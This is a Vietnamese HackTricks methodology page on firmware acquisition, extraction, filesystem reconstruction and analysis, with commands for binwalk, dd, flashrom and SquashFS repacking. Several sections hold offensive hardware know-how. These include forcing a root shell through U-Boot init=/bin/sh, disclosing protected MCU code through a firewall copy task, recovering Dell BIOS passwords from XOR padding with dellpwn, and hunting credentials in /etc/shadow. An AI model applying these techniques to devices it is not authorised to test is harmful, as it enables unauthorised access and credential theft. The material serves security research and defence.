# <span class="translation-source-anchor" id="firmware-analysis"></span>Phân tích firmware

{{#include ../../banners/hacktricks-training.md}}

Đối với bước giải mã phần mềm cơ sở trong chuỗi truy cập dịch vụ DDS/RTPS, hãy xem [bước pivot kết hợp Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Giới thiệu**

### <span class="translation-source-anchor" id="related-resources"></span>Tài nguyên liên quan

Để trích xuất firmware qua các giao tiếp phần cứng có thể truy cập, hãy xem [Trích xuất firmware qua UART có hỗ trợ bảng điều khiển](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) và [Trích xuất dữ liệu từ bộ nhớ flash SPI](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Để ghi lại dữ liệu UART lặp lại được trong lúc khởi động, trước khi truy cập bảng điều khiển, hãy xem [Điều khiển nguồn bằng SCPI và thu thập dữ liệu bằng máy hiện sóng](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Firmware là phần mềm thiết yếu giúp thiết bị hoạt động chính xác bằng cách quản lý và hỗ trợ giao tiếp giữa các thành phần phần cứng và phần mềm mà người dùng tương tác. Firmware được lưu trữ trong bộ nhớ cố định, đảm bảo thiết bị có thể truy cập các chỉ dẫn quan trọng ngay khi được bật nguồn, từ đó khởi chạy hệ điều hành. Kiểm tra và có thể sửa đổi firmware là một bước quan trọng để xác định các lỗ hổng bảo mật.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Thu thập thông tin**

**Thu thập thông tin** là bước khởi đầu quan trọng để tìm hiểu cấu tạo của thiết bị và các công nghệ mà thiết bị sử dụng. Quá trình này bao gồm thu thập dữ liệu về:

- Kiến trúc CPU và hệ điều hành đang chạy
- Thông tin cụ thể về bộ nạp khởi động
- Bố trí phần cứng và các bảng dữ liệu
- Số liệu về cơ sở mã và vị trí mã nguồn
- Thư viện bên ngoài và loại giấy phép
- Lịch sử cập nhật và chứng nhận theo quy định
- Sơ đồ kiến trúc và luồng hoạt động
- Đánh giá bảo mật và các lỗ hổng đã xác định

Để phục vụ mục đích này, các công cụ **tình báo nguồn mở (OSINT)** vô cùng hữu ích; việc phân tích các thành phần phần mềm nguồn mở hiện có thông qua quy trình rà soát thủ công và tự động cũng vậy. Các công cụ như [Coverity Scan](https://scan.coverity.com) và [LGTM của Semmle](https://lgtm.com/#explore) cung cấp khả năng phân tích tĩnh miễn phí, có thể tận dụng để tìm ra các vấn đề tiềm ẩn.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Thu thập firmware**

Có thể thu thập firmware bằng nhiều cách khác nhau, mỗi cách có mức độ phức tạp riêng:

- **Trực tiếp** từ nguồn (nhà phát triển, nhà sản xuất)
- **Tự xây dựng** theo hướng dẫn được cung cấp
- **Tải xuống** từ các trang hỗ trợ chính thức
- Sử dụng các truy vấn **Google dork** để tìm các tệp firmware được lưu trữ
- Truy cập trực tiếp vào **dịch vụ lưu trữ đám mây** bằng các công cụ như [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Chặn **bản cập nhật** bằng các kỹ thuật trung gian (man-in-the-middle)
- **Trích xuất** từ thiết bị qua các kết nối như **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) hoặc **PICit**
- **Nghe lén** các yêu cầu cập nhật trong quá trình giao tiếp của thiết bị
- Xác định và sử dụng **các điểm cuối cập nhật được mã hóa cứng**
- **Trích xuất bản dump** từ bootloader hoặc mạng
- **Tháo và đọc** chip lưu trữ khi mọi cách khác đều thất bại, bằng các công cụ phần cứng phù hợp

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Chỉ có nhật ký UART: buộc mở shell root qua biến môi trường U-Boot trong bộ nhớ flash

Nếu UART RX bị bỏ qua (chỉ có nhật ký), bạn vẫn có thể buộc mở shell init bằng cách **chỉnh sửa blob môi trường U-Boot** ngoại tuyến:<sup>[[6]](#references)</sup>

1. Trích xuất bộ nhớ flash SPI bằng kẹp SOIC-8 và bộ nạp (3.3V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Xác định phân vùng môi trường U-Boot, chỉnh sửa `bootargs` để thêm `init=/bin/sh`, rồi **tính lại CRC32 của môi trường U-Boot** cho blob.
3. Ghi lại chỉ phân vùng môi trường rồi khởi động lại; một shell sẽ xuất hiện trên UART.

Cách này hữu ích trên các thiết bị nhúng khi shell của bootloader bị vô hiệu hóa nhưng vẫn có thể ghi vào phân vùng môi trường thông qua quyền truy cập flash bên ngoài.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Tiết lộ mã được bảo vệ thông qua tác vụ sao chép của Firewall

Một số MCU cho phép mã ứng dụng không được bảo vệ gọi đến một cổng trung gian của vùng được bảo vệ thay vì đọc trực tiếp Flash được bảo vệ. Sau khi thực thi được mã ứng dụng, hãy kiểm tra từng tác vụ cổng trung gian như một nguyên hàm truyền bộ nhớ riêng biệt. Trong trường hợp Cypherock X1, cổng gọi Firewall của STM32L4 chấp nhận một tác vụ, một con trỏ `data` bên ngoài, độ dài và một `address` được bảo vệ. Một tác vụ ghi đã không từ chối con trỏ nguồn `data` trỏ vào Code của Firewall. Bên gọi không thể đọc trực tiếp mã đó, nhưng chính cổng trung gian có thể sao chép mã vào bộ nhớ không mất dữ liệu được bảo vệ, nơi một tác vụ đọc được cho phép có thể truy xuất.<sup>[[15]](#references)</sup>

Để tái tạo kiểu tiết lộ này, hãy xác định một trang lưu trữ được bảo vệ có thể ghi và có tác vụ đọc tương ứng, đặt nguồn ghi lần lượt vào các địa chỉ mã được bảo vệ, rồi đọc lại các byte đã lưu tạm. Hãy kiểm tra phương tiện lưu trữ trước khi lặp lại thao tác ghi: trong trường hợp này đó là Flash, nên cần xóa trang trước khi sử dụng lại. Các nhà nghiên cứu đã sử dụng một quy trình xóa rồi khôi phục nội dung Secure Data Storage hợp lệ, sau đó lưu tạm mã vào phần dung lượng trống còn lại thay vì ghi đè lên dữ liệu ví. Việc này đòi hỏi thực thi mã trên MCU và có cổng gọi khả dụng; đây không phải là cách vượt qua xác thực để đọc trực tiếp từ một máy chủ chưa xác thực.<sup>[[15]](#references)</sup>

Mã khôi phục được có thể làm lộ ra [những lỗ hổng về độ tin cậy trong quy trình cập nhật chương trình cơ sở và tính toàn vẹn của quá trình khởi động](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Phân tích chương trình cơ sở

Giờ đây, khi bạn đã **có chương trình cơ sở**, bạn cần trích xuất thông tin về nó để biết cách xử lý. Một số công cụ bạn có thể dùng:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Nếu không tìm được nhiều thông tin bằng các công cụ đó, hãy kiểm tra **entropy** của ảnh bằng `binwalk -E <bin>`. Entropy thấp nghĩa là ảnh có thể không được mã hóa. Entropy cao thì có khả năng ảnh đã được mã hóa (hoặc nén theo cách nào đó).

Ngoài ra, bạn có thể dùng các công cụ sau để trích xuất **các tệp được nhúng trong chương trình cơ sở**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Hoặc dùng [**binvis.io**](https://binvis.io/#/) ([mã nguồn](https://code.google.com/archive/p/binvis/)) để kiểm tra tệp.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Tài nguyên hình ảnh thô trong bộ nhớ flash ngoài

Bản dump SPI bên ngoài không nhất thiết là chương trình cơ sở thực thi của MCU. Với mục tiêu Cortex-M, hãy so sánh phần đầu của từng vùng mã ứng viên với sơ đồ bộ nhớ của thiết bị: bảng vector thông thường bắt đầu bằng một con trỏ ngăn xếp SRAM hợp lý và địa chỉ trình xử lý đặt lại nằm trong bộ nhớ có thể thực thi. Chỉ riêng việc không có bảng vector ở offset 0 không chứng minh rằng toàn bộ chip không có mã; hãy kiểm tra các offset khác và cách bố trí khởi động. Nếu `binwalk` không tìm thấy vùng chứa nào, hãy kiểm tra các byte thô và đối chiếu địa chỉ đọc flash từ [bản ghi SPI đã giải mã](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) với những thao tác tải màn hình mới.<sup>[[14]](#references)</sup>

Đối với vùng chứa tài nguyên màn hình, hãy thử các định dạng pixel và kích thước có thể có thay vì mặc định đó là PNG/JPEG. Thiết bị được đề cập sử dụng các khung hình **RGB565 little-endian 80×160** : với hai byte mỗi pixel, một khung hình có kích thước **25.600 byte** (25 KiB), chứ không phải 24 kilobit. Địa chỉ đọc flash đã giải mã xác định được offset của tài nguyên màn hình; nhà nghiên cứu chuyển đổi một hình ảnh đã chuẩn bị bằng `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, thay tài nguyên có cùng kích thước trong bản dump gốc, ghi dữ liệu bằng `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`, rồi xác nhận hình ảnh mới trên màn hình. Điều này chứng minh rằng *các tài nguyên màn hình bên ngoài có thể ghi được*, chứ không phải việc trích xuất hoặc ghi lại chương trình cơ sở bên trong MCU. Hãy giữ lại bản dump gốc và xác minh kích thước, thứ tự byte, offset cùng độ dài dữ liệu thay thế trước khi ghi bất kỳ dữ liệu nào.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Phân tích flash sai khác và kho bí mật XOR có thể khôi phục

Khi định dạng lưu trữ của một cài đặt chương trình cơ sở không được tài liệu hóa, trước tiên hãy thực hiện nhiều lần đọc flash tương ứng, chỉ thay đổi **duy nhất một** cài đặt, dump lại toàn bộ chip rồi so sánh các offset. Lặp lại thử nghiệm với các giá trị được kiểm soát sẽ giúp phân biệt cài đặt đó với bộ đếm và siêu dữ liệu ghi; các thay đổi xuất hiện ở offset mới thay vì tại chỗ cho thấy kho lưu trữ chỉ ghi nối thêm hoặc có cấu trúc dạng nhật ký. Hãy giữ lại các mục đã xóa/đánh dấu xóa vì byte dữ liệu của chúng có thể vẫn khôi phục được.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Sau khi xác định được vùng cần tìm, hãy trích xuất các mô-đun chương trình cơ sở bằng những công cụ như `binwalk`, rồi dịch ngược phần ghi/xác thực bằng Ghidra. Hãy xác nhận ranh giới trường, phần đệm, cách lập chỉ mục khóa và cách dẫn xuất khóa trong mã, thay vì chỉ suy đoán cơ chế từ các mẫu bản mã.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Khôi phục khóa từ phần đệm số 0 đã mã hóa

Như mô tả trong [Mã hóa dựa trên XOR](../../crypto/symmetric/#xor-based-encryption), bản rõ đã biết cho biết các byte dòng khóa tại cùng độ lệch. Trường có kích thước cố định đặc biệt dễ bị lộ khi phần đệm bằng 0 trải dài qua mọi chỉ số của khóa XOR lặp lại: phần đệm đã mã hóa trực tiếp tiết lộ các byte khóa đó vì `0x00 XOR key_byte = key_byte`. Nếu mọi chỉ số khóa đều được bao phủ, hãy khôi phục khóa từ phần cuối bản mã rồi giải mã các byte có dữ liệu.<sup>[[12]](#references)</sup>

Định dạng mật khẩu BIOS DVAR dễ bị tấn công của Dell là một ví dụ cụ thể: byte `0` trong trường 32 byte là bản rõ, còn các byte `1..31` sử dụng khóa lặp dài 20 byte.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Với độ dài mật khẩu `L`, các vị trí `L..31` là số không trước khi XOR. Khi `L <= 12`, các vị trí đó bao phủ mọi chỉ số khóa, do đó có thể khôi phục toàn bộ khóa và mật khẩu mà không cần vét cạn:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Trích xuất khóa từ hồ sơ lưu trữ

Đừng phân tích từng bản ghi riêng lẻ. Khóa DVAR được tạo gần đúng theo công thức `modified_md5(device_seed || variable_GUID || password[0])`: seed thiết bị và GUID là cố định, còn đầu vào duy nhất phụ thuộc vào mật khẩu là byte đầu tiên ở dạng rõ. Điều này tạo ra tối đa 256 khóa cho mỗi thiết bị, và các bản ghi bắt đầu bằng cùng một byte sẽ dùng chung khóa. Hãy nhóm các bản ghi đang hoạt động và đã xóa theo byte đó; một bản ghi cũ ngắn có thể làm lộ toàn bộ khóa qua phần đệm và giải mã một bản ghi hiện tại dài hơn, dù phần đệm của chính bản ghi đó không đủ. Do đó, việc thay đổi mật khẩu có thể làm tăng mức độ lộ lọt nếu bản mã cũ chỉ được đánh dấu xóa thay vì xóa hẳn.<sup>[[12]](#references)</sup>

Công cụ [`dellpwn`](https://github.com/R3n5k1/dellpwn) định vị DVAR, xác thực các bản ghi ứng viên, khôi phục mật khẩu và có thể hiển thị các byte thô đã lưu/byte khóa. Hãy tạo bản dựng từ một bản checkout rồi quét ảnh flash đã xác minh như sau:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Với các bộ phân tích cú pháp tùy chỉnh, hãy loại bỏ kết quả dương tính giả dựa trên cấu trúc bản ghi, các ràng buộc về ký tự in được, kiểm tra phần đệm bằng không, entropy khóa và tính nhất quán tại vị trí khóa lặp vòng. Nếu các bản dump lặp lại cho thấy một số ít bit bị lật theo từng lần ghi, hãy liệt kê các mặt nạ đã quan sát được và xếp hạng các phương án hiệu chỉnh bằng những ràng buộc này; tuy nhiên, hãy báo cáo các ký tự chưa xác định thay vì trình bày kết quả theo heuristic như thể đó là khôi phục chính xác.<sup>[[12]](#references)</sup>

Trình xác thực mật khẩu nên lưu hàm băm một chiều có salt và được lặp nhiều lần thay vì bản mã có thể đảo ngược; các kho lưu trữ dạng log nên xóa an toàn dữ liệu bí mật đã bị thay thế.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Lấy hệ thống tệp

Với các công cụ đã được bình luận trước đó như `binwalk -ev <bin>`, bạn hẳn đã có thể **trích xuất hệ thống tệp**.\
Binwalk thường trích xuất vào bên trong một **thư mục được đặt tên theo loại hệ thống tệp**, thường là một trong những loại sau: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Trích xuất hệ thống tệp thủ công

Đôi khi, binwalk **không có byte ma thuật của hệ thống tệp trong các chữ ký**. Trong những trường hợp này, hãy dùng binwalk để **tìm độ lệch của hệ thống tệp và tách phần hệ thống tệp đã nén** khỏi tệp nhị phân, rồi **trích xuất thủ công** hệ thống tệp theo loại của nó bằng các bước bên dưới.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Chạy **lệnh dd** sau để tách hệ thống tệp Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Ngoài ra, cũng có thể chạy lệnh sau.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Đối với squashfs (được dùng trong ví dụ trên)

`$ unsquashfs dir.squashfs`

Sau đó, các tệp sẽ nằm trong thư mục "`squashfs-root`".

- Tệp lưu trữ CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Đối với hệ thống tệp jffs2

`$ jefferson rootfsfile.jffs2`

- Dành cho hệ thống tệp ubifs sử dụng bộ nhớ flash NAND

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Đóng gói lại rootfs SquashFS bên trong ảnh flash thô

Để sửa đổi hệ thống tệp gốc SquashFS trong bản dump flash thô, hãy lấy vị trí bắt đầu và dung lượng phân vùng từ bảng phân vùng của thiết bị đích, rồi chỉ trích xuất vùng đó. Trong bản dump Contra Pocket Player 128 MiB được ghi chép, rootfs bắt đầu tại LBA 32768 và chiếm 133120 sector, mỗi sector 512 byte (65 MiB). Tạo lại với kiểu nén gzip ban đầu và kích thước khối 131072 byte. Kiểm tra để bảo đảm kết quả vừa với phân vùng trước khi ghi vào một bản sao của toàn bộ bản dump. Thao tác ghi RockUSB cuối cùng tùy thuộc vào thiết bị; quy trình này không vượt qua các bước kiểm tra chữ ký firmware trên những thiết bị khác.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Hãy dùng hệ thống tệp phân biệt chữ hoa chữ thường để trích xuất và đóng gói lại. Rootfs này chứa cả liên kết tượng trưng `libMali.so` và `libmali.so`. Trên ổ đĩa macOS không phân biệt chữ hoa chữ thường, `unsquashfs` không thể tạo cả hai; liên kết bị thiếu có thể khiến RetroArch không khởi chạy sau khi nạp lại firmware. Hãy kiểm tra để bảo đảm cả hai liên kết vẫn còn sau khi trích xuất, trước khi tạo lại ảnh.<sup>[[20]](#references)</sup>

Để biết cách diễn giải bảng phân vùng, xem [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Để tìm hiểu bối cảnh xác minh chữ ký, xem [Tính toàn vẹn của firmware](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Tái dựng hệ thống tệp gốc nhúng bị chia tách

Nếu bản dump eMMC/SSD thô chứa tiêu đề hệ thống tệp hợp lệ nhưng các độ lệch siêu dữ liệu vượt quá phân vùng danh định, đừng vội kết luận dữ liệu bị hỏng. Mã khởi động nhúng có thể dùng Device Mapper để ghép thiết bị gốc thực tế từ nhiều dải vật lý, vì vậy việc trích xuất một phân vùng GPT chỉ tạo ra phân đoạn đầu tiên.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Phân loại nhanh toàn bộ ảnh đĩa

Trước tiên, hãy xác minh quá trình thu thập đã hoàn tất, kích thước đã ổn định và không còn tiến trình ghi nào đang giữ ảnh đĩa. Nếu tên tệp mã hóa địa chỉ bắt đầu/kết thúc, hãy so sánh phạm vi đó với số byte thực tế. Khôi phục GPT ở chế độ chỉ đọc và chỉ gắn phạm vi cần thiết; **đừng** chạy `vgchange -ay` trên một volume vật lý không đáng tin cậy tại máy trạm vì có thể xảy ra xung đột nhóm volume và ghi dữ liệu ngoài ý muốn.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Ưu tiên dùng máy ảo có thể loại bỏ sau khi sử dụng nếu logic khởi động ban đầu hoặc ngăn xếp LVM cần truy cập toàn bộ ảnh đĩa. Nhật ký khởi động cũ từ phân vùng khởi động tiêu chuẩn đặc biệt hữu ích: bộ nạp khởi động có thể đã ghi lại độ lệch của vùng chứa độc quyền, độ dài thành phần, lựa chọn khe, quy tắc căn chỉnh và quá trình xác minh chữ ký. Dùng các giá trị đó để trích xuất dòng lệnh/kernel/initramfs nhúng, rồi xác thực riêng từng đầu ra bằng `file`, byte ma thuật và `binwalk`; đọc đến cuối vùng chứa có thể vô tình nối thêm initrd, đối tượng ACPI, hoặc chữ ký vào kernel.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Khôi phục ánh xạ khối tại thời điểm khởi động

Giải nén initramfs của kernel và phân tích ngược `/init` cùng mọi thư viện lưu trữ. Trong [Công cụ đảo ngược & phương pháp cơ bản](../../reversing/reversing-tools-basic-methods/), hãy lần theo các tham chiếu chuỗi cho `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` và các đường dẫn phân vùng; sau đó lần theo mã chọn khe A/B đang hoạt động và tạo bảng. Các điểm bắt đầu hữu ích trong radare2 là `r2 -A init`, `afl`, `pdf @ main` và `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Target linear ánh xạ các dải liên tiếp của một thiết bị ảo sang các dải trên một hoặc nhiều thiết bị nền. Bảng hai phân đoạn được khôi phục thường có dạng sau (mọi vị trí và độ dài đều tính theo sector 512 byte):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Hãy tái tạo chính xác phép tính số học của mã máy, bao gồm độ rộng số nguyên, phép dịch bit và chuyển đổi đơn vị. Ví dụ, biểu thức sau làm tròn xuống kích thước byte đến ranh giới 4 KiB rồi mới chuyển đổi sang sector 512 byte; thay bằng `p4_bytes // 512` sẽ dịch phần cuối được chọn đi `p4_bytes % 4096` mỗi khi phân vùng không căn chỉnh theo trang.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Tái tạo một ảnh phân tích phẳng bằng cách sao chép các dải theo thứ tự trong bảng với các khối có giới hạn, thay vì nạp toàn bộ bản dump phương tiện vào bộ nhớ. Cách này cũng tránh tạo các thiết bị mapper trên máy chủ. Hãy giữ các độ lệch lấy từ GPT, số sector đảo ngược và độ dài đầu ra kết quả thành các điều kiện kiểm tra riêng.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Phân biệt hỏng dữ liệu với lỗi tái dựng có độ lệch cố định

Với SquashFS, hãy kiểm tra magic `hsqs` và giải mã trường `bytes_used` 64 bit theo little-endian tại độ lệch 40 của superblock trước khi chạy `unsquashfs`. Nếu quá trình giải nén thất bại ở nhiều cấu trúc không liên quan, hãy tìm kiếm trong một vùng rộng quanh các vị trí dự kiến và yêu cầu các ứng viên có cấu trúc vững chắc: một khối siêu dữ liệu có thể giải nén, nhiều mục thư mục hợp lệ liên tiếp, các trường inode hợp lý, inode gốc nhất quán với số lượng inode hoặc cấu trúc siêu dữ liệu toàn vẹn hợp lệ. Một phép khớp ma thuật đơn lẻ là chưa đủ.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Khi cùng một độ lệch có dấu khiến các cấu trúc độc lập trở nên hợp lệ—chẳng hạn như siêu dữ liệu thư mục và bản ghi verity—nguyên nhân có khả năng cao là lỗi có tính hệ thống ở điểm bắt đầu phân đoạn, chứ không phải thiếu byte. Hãy quay lại phép tính đảo ngược và tìm phần dư bị loại bỏ, vấn đề dấu, tràn số hoặc làm tròn theo sector/trang trước khi thử khôi phục dữ liệu mồ côi hay vá siêu dữ liệu hệ thống tệp.<sup>[[9]](#references)</sup>

Cuối cùng, hãy phân biệt rõ các ranh giới bảo vệ: các ổ LUKS được niêm phong bằng TPM bảo vệ tính bảo mật của dữ liệu, trong khi ánh xạ dm-verity có chữ ký bảo vệ tính toàn vẹn của hệ thống tệp gốc. TPM phần mềm không thể khôi phục khóa được niêm phong bằng TPM vật lý ban đầu; việc khởi động SquashFS đã chỉnh sửa thông qua một init chỉ dùng cho nghiên cứu và bỏ qua xác minh verity cũng không giả mạo chữ ký hay phá vỡ dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Phân tích firmware

Sau khi thu được firmware, việc phân tích kỹ lưỡng là thiết yếu để hiểu cấu trúc và các lỗ hổng tiềm ẩn của nó. Quá trình này bao gồm việc sử dụng nhiều công cụ để phân tích và trích xuất dữ liệu có giá trị từ ảnh firmware.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Công cụ phân tích ban đầu

Để xem thêm các công cụ và tài liệu đọc về phân tích firmware, hãy xem [mục firmware trong Công cụ và Tài nguyên của Bên thứ ba](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Có sẵn một bộ lệnh để kiểm tra sơ bộ tệp nhị phân (được gọi là `<bin>`). Các lệnh này giúp xác định loại tệp, trích xuất chuỗi, phân tích dữ liệu nhị phân và tìm hiểu chi tiết về phân vùng cũng như hệ thống tệp:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Để đánh giá trạng thái mã hóa của ảnh, hãy kiểm tra **entropy** bằng `binwalk -E <bin>`. Entropy thấp cho thấy dữ liệu có thể không được mã hóa, còn entropy cao cho thấy khả năng dữ liệu đã được mã hóa hoặc nén.

Để trích xuất **tệp nhúng**, nên dùng các công cụ và tài nguyên như tài liệu **file-data-carving-recovery-tools** và **binvis.io** để kiểm tra tệp.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Trích xuất hệ thống tệp

Thông thường, có thể dùng `binwalk -ev <bin>` để trích xuất hệ thống tệp, thường vào một thư mục được đặt tên theo loại hệ thống tệp (ví dụ: squashfs, ubifs). Tuy nhiên, khi **binwalk** không nhận diện được loại hệ thống tệp do thiếu các byte ma thuật, cần phải trích xuất thủ công. Việc này bao gồm dùng `binwalk` để xác định độ lệch của hệ thống tệp, sau đó dùng lệnh `dd` để trích xuất riêng phần hệ thống tệp:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Sau đó, tùy theo loại hệ thống tệp (ví dụ: squashfs, cpio, jffs2, ubifs), sẽ dùng các lệnh khác nhau để trích xuất thủ công nội dung.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Phân tích hệ thống tệp

Sau khi trích xuất hệ thống tệp, quá trình tìm kiếm lỗ hổng bảo mật bắt đầu. Cần chú ý đến các dịch vụ mạng nền không an toàn, thông tin xác thực được mã hóa cứng, điểm cuối API, chức năng máy chủ cập nhật, mã chưa biên dịch, tập lệnh khởi động và các tệp nhị phân đã biên dịch để phân tích ngoại tuyến.

Các **vị trí chính** và **mục** cần kiểm tra gồm:

- **etc/shadow** và **etc/passwd** để tìm thông tin xác thực người dùng
- Chứng chỉ và khóa SSL trong **etc/ssl**
- Tệp cấu hình và tập lệnh có thể chứa lỗ hổng
- Các tệp nhị phân nhúng để phân tích thêm
- Máy chủ web và tệp nhị phân thường gặp trên thiết bị IoT

Một số công cụ hỗ trợ phát hiện thông tin nhạy cảm và lỗ hổng trong hệ thống tệp:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) và [**Firmwalker**](https://github.com/craigz28/firmwalker) để tìm kiếm thông tin nhạy cảm
- [**Công cụ Phân tích và So sánh Firmware (FACT)**](https://github.com/fkie-cad/FACT_core) để phân tích firmware toàn diện
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), và [**EMBA**](https://github.com/e-m-b-a/emba) để phân tích tĩnh và động

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Kiểm tra bảo mật trên tệp nhị phân đã biên dịch

Cần rà soát cả mã nguồn lẫn các tệp nhị phân đã biên dịch trong hệ thống tệp để tìm lỗ hổng. Các công cụ như **checksec.sh** dành cho tệp nhị phân Unix và **PESecurity** dành cho tệp nhị phân Windows giúp xác định những tệp nhị phân thiếu biện pháp bảo vệ và có thể bị khai thác.

